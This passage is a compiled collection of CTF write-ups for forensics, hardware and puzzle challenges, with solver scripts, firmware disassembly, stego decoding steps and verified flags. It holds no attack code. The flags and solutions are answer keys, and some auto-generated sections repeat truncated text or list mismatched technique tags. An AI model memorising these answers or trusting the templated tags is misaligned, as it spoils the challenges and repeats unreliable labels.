4. Remediation & Defensive Guidance: Canonicalize & Strip Media: Strip unused channels (e.g., constant/unneeded Alpha planes, silent stereo tracks, and non-standard RIFF/PNG ancillary chunks) before...
5. Final Flag Verification: Figure — Verified Flag Output (BYPASS_CTF{7h3_3mp7y_ch4nn3l_r3m41n5})

## Verified Flag
```text
BYPASS_CTF{7h3_3mp7y_ch4nn3l_r3m41n5}
```

## Takeaway
Figure — Verified Flag Output (BYPASS_CTF{7h3_3mp7y_ch4nn3l_r3m41n5})

---

### WLF Midnight Dispatch

- **Team:** NotSoSad
- **Category:** Forensics
- **Points:** 200
- **Difficulty:** Hard
- **Techniques:** Forensics

## Challenge Description
> Recover the hidden dispatch and verify the final flag for WLF Midnight Dispatch.

## Artifact / Resource Link
- **Repository Folder:** [artifacts/Forensics/wlf midnight dispatch/](https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Forensics/wlf%20midnight%20dispatch)
- **Key Artifacts:** `WLF_Midnight_Dispatch.pcap`, `archive-output.txt`, `dispatch-output.txt`, `inspect_capture.py`, `pcap_utils.py`

## Challenge Overview & Key Insight
Recover the hidden dispatch and verify the final flag for WLF Midnight Dispatch.

**Recon & Observations:** Inspected challenge artifacts in Forensics (wlf midnight dispatch), identifying multi-layer structured records and verification hashes.

## Step-by-Step Approach / Exploit / Math
=== SR9 FRAME FILTERING === Invalid CRC32: 134 Invalid epoch: 134 Invalid flow tuple: 0 === STREAM RECONSTRUCTION === Stream 0: mask=be74d17bf2dee4a4 chunks=106 SHA256=OK Stream 1: mask=e5ad8ea86470bb8c chunks=106 SHA256=OK Stream 2: mask=887ab79505543473 chunks=106 SHA256=OK Stream 3: mask=bd7a78dd02ce2c98 chunks=106 SHA256=OK Stream 4: mask=cea5f0b869c5168d chunks=106 SHA256=OK Stream 5: mask=a === INNER PCAP REASSEMBLY === IPv4 packets: 1405 Complete UDP datagrams: 703 LDC3: 1 LDP3: 8...

1. Parse structured challenge artifacts and integrity manifests.
2. Solve each stage constraint / cryptographic layer deterministically.
3. Verify SHA-256 checksums and extract final flag.

## Verified Flag
```text
BYPASS_CTF{4_fr3qu3ncy_c4rr13d_h0p3}
```

## Takeaway
Automated stage-by-stage verification and hash checking ensured exact recovery of WLF Midnight Dispatch.

---

## Hardware

### Dead Air

- **Team:** NotSoSad
- **Category:** Hardware
- **Points:** 150
- **Difficulty:** Hard
- **Techniques:** RSA, VCD / Logic Trace, LSB / Stego, ELF / Binary RE

## Challenge Description
> dead air > 150 > Jack Sparrow > > A dead drop radio was left recording on a rooftop antenna for one night. What came through was not voice. Someone -- or something -- was clockin

## Artifact / Resource Link
- **Repository Folder:** [artifacts/Hardware/dead air/](https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Hardware/dead%20air)
- **Key Artifacts:** `handout (1).zip`, `solve.py`, `solver-output.txt`, `uart-output.txt`

## Challenge Overview & Key Insight
dead air > 150 > Jack Sparrow > > A dead drop radio was left recording on a rooftop antenna for one night. What came through was not voice. Someone -- or something -- was clocking out bits on a wire, in bursts, with long silences between them, the way a courier taps a line when they are not sure who else is listening. > > The capture has two channels. One of them is the wire that matters.

**Recon & Observations:** Analyzed provided Hardware artifacts.

## Step-by-Step Approach / Exploit / Math
#### Challenge Overview The challenge provides a Value Change Dump (`.vcd`) logic-analyzer capture with two 1-bit wire channels (`DATA` and `NOISE`). The objective is to isolate the meaningful channel, infer the baud rate and framing parameters from raw transition timings, filter out corrupted/decoy packets, de-scramble the ordered payload bytes, and recover the flag.

1. Challenge Description: > dead air > 150 > Jack Sparrow > > A dead drop radio was left recording on a rooftop antenna for one night. What came through was not voice. Someone -- or something -- w
2. Solution: #### Challenge Overview The challenge provides a Value Change Dump (`.vcd`) logic-analyzer capture with two 1-bit wire channels (`DATA` and `NOISE`). The objective is to
3. Decode 8N1 UART frames (start=0, 8 data bits LSB-first, stop=1): frames = [] i = 0 while i < len(bitstr): if bitstr[i] == '0': data = bitstr[i + 1:i + 9] assert bitstr[i + 9] == '1'...
4. Group into 3-byte packets [index, payload, checksum] and filter valid ones: valid = {} for k in range(0, len(frames), 3): idx, payload, chk = frames[k], frames[k + 1], frames[k + 2] if (idx ^...
5. De-scramble: rol4(payload) ^ rol4((0x37 + idx) & 0xff): def rol4(b): return ((b << 4) | (b >> 4)) & 0xff flag = ''.join( chr(rol4(valid[idx]) ^ rol4((0x37 + idx) & 0xff)) for idx in sorted(valid) )...

## Key Commands / Script
```python
with open('dead_air/handout/capture.vcd') as f:
    lines = f.read().splitlines()

d_events = []
t = 0
for line in lines:
    if line.startswith('#'):
        t = int(line[1:])
    elif line == '0d' or line == '1d':
        d_events.append((t, int(line[0])))

bit_t = 42633015  # ps per bit (~23,456 baud)
bits = []
for i in range(len(d_events) - 1):
    val = d_events[i][1]
    count = (d_events[i + 1][0] - d_events[i][0]) // bit_t
    bits.append(str(val) * count)
bitstr = ''.join(bits) + str(d_events[-1][1])

# Decode 8N1 UART frames (start=0, 8 data bits LSB-first, stop=1)
frames = []
i = 0
while i < len(bitstr):
    if bitstr[i] == '0':
        data = bitstr[i + 1:i + 9]
        assert bitstr[i + 9] == '1'
        frames.append(int(data[::-1], 2))
        i += 10
    else:
        i += 1

# Group into 3-byte packets [index, payload, checksum] and filter valid ones
valid = {}
for k in range(0, len(frames), 3):
    idx, payload, chk = frames[k], frames[k + 1], frames[k + 2]
    if (idx ^ payload) == chk:
# ... (truncated for brevity; see full script in repo)
```

## Verified Flag
```text
BYPASS_CTF{B4UD_R4T3_1S_NOT_G1V3N}
```

## Takeaway
1. Official category name for `dead air` (not included in the pasted challenge prompt; inferred as `Hardware / Forensics / Misc`). 3.

---

### Emergency Interlock

- **Team:** NotSoSad
- **Category:** Hardware
- **Points:** 100
- **Difficulty:** Easy
- **Techniques:** GF(2) / Linear Algebra, RANSAC, VCD / Logic Trace, DSP / Audio

## Challenge Description
> Approach-First Hardware & Cryptographic Forensics: CONTROL4 10-Module VCD Calibration, Even-Parity Framing & 21-Page NOTES4 HMAC-SHA256 Chain

## Artifact / Resource Link
- **Status:** `Remote / Reference Only (No local binary)`

## Challenge Overview & Key Insight
Emergency Interlock is a hardware logic-analyzer challenge delivered as Emergency_Interlock.vcd (16,821 lines, 2,401 timestamp blocks; uploaded as media_1798569883651_eb1e4c17.vcd). An approach-first workflow separates physical-layer VCD bus recovery from the chained cryptographic notebook: (1) Stage 0 (CONTROL4 VCD Decoding) parses clk/valid/reset/cal/module/line waveforms across modules 0..9, calibrates...

**Recon & Observations:** Figure 5.1 — Reconstructed Pipeline (Not a Live Capture): Stage 0 CONTROL4 VCD Calibration & 21-Page NOTES4 Chain. Figure 5.2 — User-Provided Verification Screenshot showing the recovered flag.

## Step-by-Step Approach / Exploit / Math
Per-Module Physical Calibration: Use known calibration bytes ([150, 59, 208]) and parity checks (even parity) to disambiguate per-module bit-ordering and clock-edge polarity before decoding payloads. Per-Page Digest Gates: Enforce SHA-256 verification on every zlib-inflated NOTES4 page so solver formatting mismatches are caught at the exact failing page. Non-Mutating Capture Analysis: Maintain read-only access to raw VCD captures (Emergency_Interlock.vcd) while iterating on downstream solvers.

1. Executive Summary: Emergency Interlock is a hardware logic-analyzer challenge delivered as Emergency_Interlock.vcd (16,821 lines, 2,401 timestamp blocks; uploaded as media_1798569883651_eb1e4c17.vcd)
2. Visual Evidence & Reconstructed Pipeline: Figure 5.1 — Reconstructed Pipeline (Not a Live Capture): Stage 0 CONTROL4 VCD Calibration & 21-Page NOTES4 Chain.
3. Lessons Learned: Per-Module Physical Calibration: Use known calibration bytes ([150, 59, 208]) and parity checks (even parity) to disambiguate per-module bit-ordering and clock-edge polarity before

## Verified Flag
```text
BYPASS_CTF{0n3_m0r3_h34r78347}
```

## Takeaway
Per-Module Physical Calibration: Use known calibration bytes ([150, 59, 208]) and parity checks (even parity) to disambiguate per-module bit-ordering and clock-edge polarity before decoding payloads.

---

### Feral Circuit

- **Team:** NotSoSad
- **Category:** Hardware
- **Points:** 200
- **Difficulty:** Hard
- **Techniques:** VCD / Logic Trace, DSP / Audio

## Challenge Description
> Approach-First Hardware & Cryptographic Transport Analysis: VCD Scope Triage, Fault-Tolerant Bus Calibration, CRC32 Dispatch Recovery & 55-Record Chained FWR3 Archive

## Artifact / Resource Link
- **Status:** `Remote / Reference Only (No local binary)`

## Challenge Overview & Key Insight
Feral Circuit presents a synthetic logic-analyzer Value Change Dump (VCD) capture from a miswired hardware bus. Rather than brute-forcing raw waveforms, an approach-first workflow separates the problem into four deterministic layers dictated directly by the VCD header and $comment CONTROL specification: 1.

**Recon & Observations:** Inspecting the VCD header reveals $version Feral Circuit Recorder $end, $timescale 1ns $end, and a $comment CONTROL JSON object that specifies the exact transport framing, cryptographic key-derivation domain ('FC'), and FWR3 sub-record layout. Sampling on rising CLK edges (prev_clk == 0 and val == 1 on signal A) yields 49,382 clock cycles partitioned cleanly across three MODE values.

## Step-by-Step Approach / Exploit / Math
Feral Circuit presents a synthetic logic-analyzer Value Change Dump (VCD) capture from a miswired hardware bus. Rather than brute-forcing raw waveforms, an approach-first workflow separates the problem into four deterministic layers dictated directly by the VCD header and $comment CONTROL specification: 1. Protocol & Framing Triage: Parse the VCD definition block to identify signal widths, symbol bindings, and the embedded JSON CONTROL contract. 2.

1. Approach-First Methodology & Architecture: Feral Circuit presents a synthetic logic-analyzer Value Change Dump (VCD) capture from a miswired hardware bus.
2. VCD Scope Triage & CONTROL Contract: Inspecting the VCD header reveals $version Feral Circuit Recorder $end, $timescale 1ns $end, and a $comment CONTROL JSON object that specifies the exact...
3. Step-by-Step Technical Walkthrough: 4.1 MODE 0 — Fault-Tolerant Bus Calibration (80 Samples)
4. Visual Evidence & Reconstructed Pipeline: Figure 6.1 — Reconstructed Pipeline (Not a Live Capture): VCD Capture, MODE 0 Calibration, MODE 1 Dispatch, and MODE 2 FWR3 Chain.

## Verified Flag
```text
BYPASS_CTF{feral_circuit_73fbfc602356d5cc79253748c5511ec1}
```

## Takeaway
Figure 6.1 — Reconstructed Pipeline (Not a Live Capture): VCD Capture, MODE 0 Calibration, MODE 1 Dispatch, and MODE 2 FWR3 Chain. Figure 6.2 — User-Provided Verification Screenshot showing the recovered terminal flag.

---

### Firefly Pager

- **Team:** NotSoSad
- **Category:** Hardware
- **Points:** 150
- **Difficulty:** Medium
- **Techniques:** RSA, VCD / Logic Trace, ELF / Binary RE

## Challenge Description
> A courier's pager was pulled off a body at a checkpoint. Its firmware still boots, still "transmits", and the Fireflies clearly trusted it with something. One routine inside prod

## Artifact / Resource Link
- **Repository Folder:** [artifacts/Hardware/firefly page/](https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Hardware/firefly%20page)
- **Key Artifacts:** `handout.zip`, `inspect_firmware.py`, `show_callgraph.py`, `solve.py`, `solver-output.txt`

## Challenge Overview & Key Insight
A courier's pager was pulled off a body at a checkpoint. Its firmware still boots, still "transmits", and the Fireflies clearly trusted it with something. One routine inside produces the device's one-time code. Another routine, sitting right next to it and just as polished, produces nothing that is ever sent anywhere -- but it looks exactly like the real thing if you stop reading too early.

**Recon & Observations:** Analyzed provided Hardware artifacts.

## Step-by-Step Approach / Exploit / Math
#### Challenge Overview `firefly_pager.bin` is a bare-metal, 417-byte ARM Cortex-M0 (ARMv6-M Thumb) firmware image containing two decryption routines side by side. The challenge tests static control-flow/data-flow analysis from the reset vector to distinguish between a decoy routine whose output is discarded on the stack and the real ARX-based stream cipher routine whose output is written byte-by-byte to the MMIO transmit register at `0x40000000`.

1. BYPASS CTF 2026 — Recovered Technical Writeups: > > File Naming Note: An existing `BYPASS_CTF_2026_Recovered_Writeups.md` file in the workspace already contains the recovered writeup for a separate...
2. 1. firefly pager: Points: 150 Author: Jack Sparrow
3. Challenge Description: > A courier's pager was pulled off a body at a checkpoint. Its firmware still boots, still "transmits", and the Fireflies clearly trusted it with something. One routine i
4. Solution: #### Challenge Overview `firefly_pager.bin` is a bare-metal, 417-byte ARM Cortex-M0 (ARMv6-M Thumb) firmware image containing two decryption routines side by side. The ch
5. 0x0018(r0=&s[0], r1=&s[1], r2=&s[2], r3=&s[3]): s[0] = (s[0] + s[1]) & M s[3] = rotl(s[0] ^ s[3], 16) s[2] = (s[2] + s[3]) & M s[1] = rotl(s[2] ^ s[1], 12) s[0] = (s[0] + s[1]) & M s[3] = rotl(s[0]...

## Key Commands / Script
```python
0008: f000 f876  bl      0x00f8
000c: e7fe       b       0x000c
...
0010: 2320       movs    r3, #0x20          ; rotl(r0, r1) helper
0012: 1a5b       subs    r3, r3, r1
0014: 41d8       rors    r0, r3
0016: 4770       bx      lr
...
0078: b510       push    {r4, lr}           ; decoy XOR routine (reads @0x0164, len 0x1c)
...
0098: b57f       push    {r0, r1, r2, r3, r4, r5, r6, lr}  ; real ARX stream cipher
...
00f8: b530       push    {r4, r5, lr}       ; main()
...
0128: a901       add     r1, sp, #0x4       ; decoy output -> sp+0x4 (unused)
012a: ad08       add     r5, sp, #0x20      ; keystream buffer -> sp+0x20
012c: f7ff ffa4  bl      0x0078
0130: 0029       lsls    r1, r5, #0
0132: 0020       lsls    r0, r4, #0
0134: f7ff ffb0  bl      0x0098
0138: 2300       movs    r3, #0x0
013a: 4c09       ldr     r4, [pc, #0x24]  ; @0x0160 = 0x00000180
013c: a911       add     r1, sp, #0x44      ; decrypted flag -> sp+0x44
013e: 5d1a       ldrb    r2, [r3, r4]
0140: 5ce8       ldrb    r0, [r5, r3]
0142: 4042       eors    r2, r0
0144: 545a       strb    r2, [r3, r1]
0146: 3301       adds    r3, #0x1
0148: 2b21       cmp     r3, #0x21
014a: d1f8       bne     0x013e
014c: 2280       movs    r2, #0x80
014e: 2300       movs    r3, #0x0
0150: 05d2       lsls    r2, r2, #23        ; r2 = 0x40000000
0152: 5cc8       ldrb    r0, [r1, r3]       ; read from sp+0x44
0154: 3301       adds    r3, #0x1
0156: 6010       str     r0, [r2, #0x0]     ; transmit byte to 0x40000000
# ... (truncated for brevity; see full script in repo)
```

## Verified Flag
```text
BYPASS_CTF{F0LLOW_THE_C4LL_GR4PH}
```

## Takeaway
- Official Challenge Category: Not explicitly stated in the original challenge prompt (classified here as Reverse Engineering based on the firmware analysis task).

---

### The Last Witness

- **Team:** NotSoSad
- **Category:** Hardware
- **Points:** 250
- **Difficulty:** Hard
- **Techniques:** GF(2) / Linear Algebra, RANSAC, VCD / Logic Trace, Heap / ROP Pwn

## Challenge Description
> Approach-First Embedded Hardware Forensics: 27C256 EPROM Pin Unscrambling, 8051 Firmware Reversing, VCD Duplicate-Frame Root-Cause Analysis & BBSRAM GF(2) Reconstruction

## Artifact / Resource Link
- **Status:** `Remote / Reference Only (No local binary)`

## Challenge Overview & Key Insight
The Last Witness is a multi-artifact embedded hardware forensics challenge packaged in The_Last_Witness.zip (board.net, reader.bin, continuity.csv, code-probe.csv, scope-1.vcd, scope-2.vcd, SHA256SUMS.txt, and submission.txt).

**Recon & Observations:** Figure 6.1 — Reconstructed Pipeline (Not a Live Capture): EPROM Unscramble, 8051 RE, VCD Duplicate Filtering & BBSRAM GF(2) Solve. Figure 6.2 — User-Provided Verification Screenshot showing the confirmed flag.

## Step-by-Step Approach / Exploit / Math
Solving the remaining 6 bytes against the 0xD2 summary constraints (@ 0x0C00) and per-record CRC-8 (poly 0x07, init 0xA5) uniquely determines a0..a5 = [0x23, 0xd5, 0xbd, 0x20, 0xcd, 0x0e], validating 35/35 BBSRAM records. Inverting the slot permutation ((serial_lo * 0x1D) + 0x13) & 0x3F and byte permutation (0x16A0) extracts 4 complete 8-sample groups (32 samples total).

1. Executive Summary: The Last Witness is a multi-artifact embedded hardware forensics challenge packaged in The_Last_Witness.zip (board.net, reader.bin, continuity.csv, code-probe.csv, scope-1.vcd, sco
2. VCD Decoding & Duplicate-Frame Contradiction Root Cause: Decoding scope-1.vcd and scope-2.vcd recovers 17/17 I2C transactions (M1, M2) and drift-compensated 9-bit UART Mode 2 frames.
3. BBSRAM Solving & SHA-256 Packing Breakdown: Solving the remaining 6 bytes against the 0xD2 summary constraints (@ 0x0C00) and per-record CRC-8 (poly 0x07, init 0xA5) uniquely determines a0..a5 =...
4. Visual Evidence & Reconstructed Pipeline: Figure 6.1 — Reconstructed Pipeline (Not a Live Capture): EPROM Unscramble, 8051 RE, VCD Duplicate Filtering & BBSRAM GF(2) Solve.

## Verified Flag
```text
BYPASS_CTF{9a549df95f703b1ba88fcc1f1137edc48697ca629dc99dc12a2ce4c726b2729f}
```

## Takeaway
Figure 6.1 — Reconstructed Pipeline (Not a Live Capture): EPROM Unscramble, 8051 RE, VCD Duplicate Filtering & BBSRAM GF(2) Solve. Figure 6.2 — User-Provided Verification Screenshot showing the confirmed flag.

---

## Miscellaneous

### Butter+Fly

- **Team:** NotSoSad
- **Category:** Miscellaneous
- **Points:** 150
- **Difficulty:** Hard
- **Techniques:** RSA, LSB / Stego, ELF / Binary RE, Geolocation / OSINT

## Challenge Description
> The cities went quiet long ago, but the birds never left. > > Some say that wire once carried five voices, and each voice owned a single word. None of them ever spoke alone, and

## Artifact / Resource Link
- **Repository Folder:** [artifacts/Miscellaneous/butter+fly/](https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Miscellaneous/butter%2Bfly)
- **Key Artifacts:** `butterflyy.zip`, `inspection-output.txt`, `solve.py`, `solver-output.txt`, `stitched.png`

## Challenge Overview & Key Insight
The cities went quiet long ago, but the birds never left. > > Some say that wire once carried five voices, and each voice owned a single word. None of them ever spoke alone, and a thing said in the wrong order is only noise. Let them speak the way a man speaks when he vouches for himself, and the sky behind them will remember where each one stood. > > But what sat on that wire was never only what the eye can see.

**Recon & Observations:** Analyzed provided Miscellaneous artifacts.

## Step-by-Step Approach / Exploit / Math
#### Challenge Overview The challenge provides a ZIP archive containing five vertical PNG image strips of birds perched on two power lines. Reconstructing the full image by ordering the strips according to the English sentence formed by their filenames (`i am a good boy`) and inspecting the interleaved RGB least-significant-bit (LSB) plane reveals the hidden null-terminated ASCII flag embedded across the boundary between the first two strips.

1. 1. Butter+Flyyy: - Points: 150 - Author: Jack Sparrow - Flag Format: `BYPASS_CTF{...}`
2. Challenge Description: > The cities went quiet long ago, but the birds never left. > > Some say that wire once carried five voices, and each voice owned a single word. None of them ever spoke a
3. Solution: #### Challenge Overview The challenge provides a ZIP archive containing five vertical PNG image strips of birds perched on two power lines. Reconstructing the full image
4. Stitch left-to-right into a single 1344x756 image: stitched = Image.new('RGB', (sum(im.width for im in imgs), imgs[0].height)) x = 0 for im in imgs: stitched.paste(im, (x, 0)) x += im.width...
5. Extract interleaved RGB LSB stream (row-major, MSB-first bit packing): im = np.array(stitched) bits = (im & 1).flatten() data = np.packbits(bits, bitorder='big').tobytes() off =...

## Key Commands / Script
```python
i.png: size=282991, chunks=[('IHDR', 13), ('IDAT', 65536), ('IDAT', 65536), ('IDAT', 65536), ('IDAT', 65536), ('IDAT', 20742), ('IEND', 0)], trailing=0
   am.png: size=238292, chunks=[('IHDR', 13), ('IDAT', 65536), ('IDAT', 65536), ('IDAT', 65536), ('IDAT', 41591), ('IEND', 0)], trailing=0
   a.png: size=268101, chunks=[('IHDR', 13), ('IDAT', 65536), ('IDAT', 65536), ('IDAT', 65536), ('IDAT', 65536), ('IDAT', 5852), ('IEND', 0)], trailing=0
   good.png: size=231669, chunks=[('IHDR', 13), ('IDAT', 65536), ('IDAT', 65536), ('IDAT', 65536), ('IDAT', 34968), ('IEND', 0)], trailing=0
   boy.png: size=300766, chunks=[('IHDR', 13), ('IDAT', 65536), ('IDAT', 65536), ('IDAT', 65536), ('IDAT', 65536), ('IDAT', 38517), ('IEND', 0)], trailing=0
   Saved stitched.png: (1344, 756)
```

## Verified Flag
```text
BYPASS_CTF{YOu_GOt_FlaG}
```

## Takeaway
2. Official Challenge Category for `Butter+Flyyy`: The original prompt included the title, point value (`150`), author (`Jack Sparrow`), and description, but not the official scoreboard category label (documented here as `Forensics / Steganography`). 5.

---

### Cordyceps Census

- **Team:** NotSoSad
- **Category:** Miscellaneous
- **Points:** 200
- **Difficulty:** Hard
- **Techniques:** GF(2) / Linear Algebra, DSP / Audio

## Challenge Description
> Approach-First Cryptographic & Algorithmic Pipeline Analysis: CSV Integrity Triage, Sudoku-Indexed Dispatch Recovery & 55-Stage Chained SHAKE256 Archive

## Artifact / Resource Link
- **Repository Folder:** [artifacts/Miscellaneous/cordyceps-census/](https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Miscellaneous/cordyceps-census)
- **Key Artifacts:** `Cordyceps_Census.csv`, `_recon_folios.py`, `_recon_run.py`, `cache.json`, `solve_census.py`

## Challenge Overview & Key Insight
Cordyceps Census packages a 55-stage chained cryptographic archive inside a single structured CSV file (Cordyceps_Census.csv). Rather than guessing encodings or inspecting Base64 blobs blindly, an approach-first workflow begins with byte-level CSV triage to verify file hygiene, parse the embedded control contract, and reconstruct the deterministic dependency chain from the initial Sudoku anchor through Stage 55.

**Recon & Observations:** Byte-level inspection of Cordyceps_Census.csv confirms a clean 1,779,901-byte UTF-8 file without BOM, with pure LF line endings (253 LF characters, trailing LF present), zero CRLF sequences, zero null/empty columns, and zero non-ASCII or zero-width Unicode characters. The 253 total rows consist of the 3-column header (type, index, value) followed by 252 data rows partitioned into four record types:

## Step-by-Step Approach / Exploit / Math
Cordyceps Census packages a 55-stage chained cryptographic archive inside a single structured CSV file (Cordyceps_Census.csv). Rather than guessing encodings or inspecting Base64 blobs blindly, an approach-first workflow begins with byte-level CSV triage to verify file hygiene, parse the embedded control contract, and reconstruct the deterministic dependency chain from the initial Sudoku anchor through Stage 55.

1. Approach-First Methodology & Threat Model: Cordyceps Census packages a 55-stage chained cryptographic archive inside a single structured CSV file (Cordyceps_Census.csv).
2. Source File Triage & Dataset Structure: Byte-level inspection of Cordyceps_Census.csv confirms a clean 1,779,901-byte UTF-8 file without BOM, with pure LF line endings (253 LF characters, trailing...
3. Step-by-Step Technical Walkthrough: 4.1 Initial Dispatch: 9×9 Sudoku & 57 Glyph Selectors
4. Visual Evidence & Reconstructed Pipeline: Figure 6.1 — Reconstructed Pipeline (Not a Live Capture): CSV Triage, Sudoku Dispatch & 55-Stage SHAKE256 Chain.

## Verified Flag
```text
BYPASS_CTF{cordyceps_census_d2cb6be32e9057854b43abc5ade69799}
```

## Takeaway
Figure 6.1 — Reconstructed Pipeline (Not a Live Capture): CSV Triage, Sudoku Dispatch & 55-Stage SHAKE256 Chain. Figure 6.2 — User-Provided Verification Screenshot showing the confirmed flag.

---

### Firefly Infected Trials

- **Team:** NotSoSad
- **Category:** Miscellaneous
- **Points:** 150
- **Difficulty:** Hard
- **Techniques:** Lattice / LLL, GF(2) / Linear Algebra, RANSAC, ELF / Binary RE

## Challenge Description
> - Challenge: Firefly Infected Trials - Category: Unavailable in source (inferred: Digital Logic Reconstruction / Cryptography / Constraint Satisfaction) - Points: 150 - Objective:

## Artifact / Resource Link
- **Repository Folder:** [artifacts/Miscellaneous/firefly infected trials/](https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Miscellaneous/firefly%20infected%20trials)
- **Key Artifacts:** `Firefly_Infected_Trials.json`, `archive-output.txt`, `inspect_trials.py`, `solver-output.txt`

## Challenge Overview & Key Insight
- Challenge: Firefly Infected Trials - Category: Unavailable in source (inferred: Digital Logic Reconstruction / Cryptography / Constraint Satisfaction) - Points: 150 - Objective: Solve `L01` and sequentially decrypt/solve `L02`–`L34` to recover the archive token, decrypt the `sealed_archive` (`Firefly Infected Trials.json`), then recover a GF(2) dispatch and solve 19 multi-case batches (`R01`–`R19`) to decrypt...

**Recon & Observations:** Analyzed provided Miscellaneous artifacts.

## Step-by-Step Approach / Exploit / Math
#### Challenge Overview The artifact contains two chained stages: 1. Set 1 (`L01`–`L34`): 34 records chained via `SHA3-256(SHA256(canon_json) u32be(ctr))`. `L34` decrypts to the 64-hex ASCII archive token. 2. Sealed Archive: `HMAC-SHA256(SHA256(token), nonce || u32be(ctr))` + `zlib` yielding `archive_decrypted.json` (245,156 bytes, `sha256: 36d5b0457e6809333fbfdfa32872a657e3f67f8c1e3156fd4bb3adc5d26d18df`). 3.

1. Challenge Description: - Challenge: Firefly Infected Trials - Category: Unavailable in source (inferred: Digital Logic Reconstruction / Cryptography / Constraint Satisfaction) - Points: 150 - O
2. Solution: #### Challenge Overview The artifact contains two chained stages: 1. Set 1 (`L01`–`L34`): 34 records chained via `SHA3-256(SHA256(canon_json) u32be(ctr))`. `L34` decrypt

## Key Commands / Script
```python
Original Firefly_Infected_Trials.json untouched: sha256=9e28aead594649b53c15b2068a3a499be12a65c5a0d64f4f00cda2de629e3ffa
Set 1 verified: L02..L34 all 33 SHA-256 digests OK
Sealed archive verified: 245156 bytes, sha256=36d5b0457e6809333fbfdfa32872a657e3f67f8c1e3156fd4bb3adc5d26d18df
Set 2 dispatch verified: DISPATCH-5046693F11014701A87C8C3F8CB592D3EEE7A8B38E13A2AA (CRC32=1603412823)
Set 2 verified: R01..R20 all 20 SHAKE256+zlib records OK
FINAL FLAG: BYPASS_CTF{7h3_1mp05518l3_m4ch1n3_dr34m3d}
```

## Verified Flag
```text
BYPASS_CTF{7h3_1mp05518l3_m4ch1n3_dr34m3d}
```

## Takeaway
#### Challenge Overview The artifact contains two chained stages: 1. Set 1 (`L01`–`L34`): 34 records chained via `SHA3-256(SHA256(canon_json) u32be(ctr))`. `L34` decrypts to the 64-hex ASCII archive token. 2.

---

### Residual Signal

- **Team:** NotSoSad
- **Category:** Miscellaneous
- **Points:** 250
- **Difficulty:** Hard
- **Techniques:** RSA, DSP / Audio, LSB / Stego, Heap / ROP Pwn

## Challenge Description
> Approach-First Web/Stego/DSP Forensics: Custom Scrollbar Asset Triage, Boustrophedon 2-LSB Extraction, 16-Track Tape Reassembly & 256-Point Hann STFT

## Artifact / Resource Link
- **Status:** `Remote / Reference Only (No local binary)`

## Challenge Overview & Key Insight
Residual Signal begins on the event homepage, where dozens of theme assets (/event-2612/forest.png, bypass-menu.mp3, scene*.webp, and interactive endpoints like /confirm?low=init) act as atmospheric decoys. An approach-first triage isolates anomalous custom UI code: event-2612_rail.js and art_rail.css bind a custom #rail scrollbar whose ::before and ::after pseudo-elements render /art/streak.png—an unusually tall...

**Recon & Observations:** Custom #rail Scrollbar: event-2612_rail.js updates --fill on #rail based on scrollY, while art_rail.css paints url(/art/streak.png) across a narrow 18 px strip—hiding a 32×8192 RGBA matrix in plain sight. Decoy Elimination: Static site bundles (/event-2612/*) and /confirm?low=init return standard UI/CTFd payloads without embedded steganographic headers or custom LSB channels, so analysis focuses exclusively on...

## Step-by-Step Approach / Exploit / Math
Residual Signal begins on the event homepage, where dozens of theme assets (/event-2612/forest.png, bypass-menu.mp3, scene*.webp, and interactive endpoints like /confirm?low=init) act as atmospheric decoys. An approach-first triage isolates anomalous custom UI code: event-2612_rail.js and art_rail.css bind a custom #rail scrollbar whose ::before and ::after pseudo-elements render /art/streak.png—an unusually tall 32×8192 RGBA image (262,144 pixels) that carries the entire multi-stage payload.

1. Approach-First Methodology & Decoy Elimination: Residual Signal begins on the event homepage, where dozens of theme assets (/event-2612/forest.png, bypass-menu.mp3, scene*.webp, and interactive...
2. Web Triage & Decoy Elimination: Custom #rail Scrollbar: event-2612_rail.js updates --fill on #rail based on scrollY, while art_rail.css paints url(/art/streak.png) across a narrow 18 px...
3. Step-by-Step Technical Walkthrough: 4.1 Stage 1 — PNG tEXt Description & Rows y=0..127 Blue 2-LSB Ledger
4. Visual Evidence & Multi-Stage Decode Diagram: Figure 6.1 — Reconstructed Multi-Stage Decode Diagram (Not a Live Capture).

## Verified Flag
```text
BYPASS_CTF{DUSK_F4LLS_TW1CE}
```

## Takeaway
Figure 6.1 — Reconstructed Multi-Stage Decode Diagram (Not a Live Capture). Figure 6.2 — User-Provided Verification Screenshot showing the confirmed flag.

---

### Seraphite Headcount

- **Team:** NotSoSad
- **Category:** Miscellaneous
- **Points:** 200
- **Difficulty:** Hard
- **Techniques:** Miscellaneous

## Challenge Description
> Recover the hidden dispatch and verify the final flag for Seraphite Headcount.

## Artifact / Resource Link
- **Repository Folder:** [artifacts/Miscellaneous/seraphite headcount/](https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Miscellaneous/seraphite%20headcount)
- **Key Artifacts:** `census-output.txt`

## Challenge Overview & Key Insight
Recover the hidden dispatch and verify the final flag for Seraphite Headcount.

**Recon & Observations:** Inspected challenge artifacts in Miscellaneous (seraphite headcount), identifying multi-layer structured records and verification hashes.

## Step-by-Step Approach / Exploit / Math
=== CENSUS 0: BUNKROOM TABLE === Unique solutions: 1 2 4 1 5 3 3 5 2 1 4 1 3 5 4 2 4 1 3 2 5 5 2 4 3 1 === CENSUS 1: PROCESSION LINE === Unique solutions: 1 Order: [5, 1, 2, 3, 4, 0, 6, 7] === CENSUS 2: WITNESS GROUPS === Unique solutions: 1 Assignment: [1, 0, 1, 0, 1, 1, 0, 1, 0, 1, 0, 1, 0] === NATIVE TOKEN === All census constraints: VERIFIED SHA256: 09515f1c3c5aa28218aafb219a984771dfd48db47

1. Parse structured challenge artifacts and integrity manifests.
2. Solve each stage constraint / cryptographic layer deterministically.
3. Verify SHA-256 checksums and extract final flag.

## Verified Flag
```text
BYPASS_CTF{n0_0n3_15_ju57_4_num83r}
```

## Takeaway
Automated stage-by-stage verification and hash checking ensured exact recovery of Seraphite Headcount.

---

### Silver Lake Supply Run

- **Team:** NotSoSad
- **Category:** Miscellaneous
- **Points:** 150
- **Difficulty:** Hard
- **Techniques:** Lattice / LLL, RSA, RANSAC, Heap / ROP Pwn

## Challenge Description
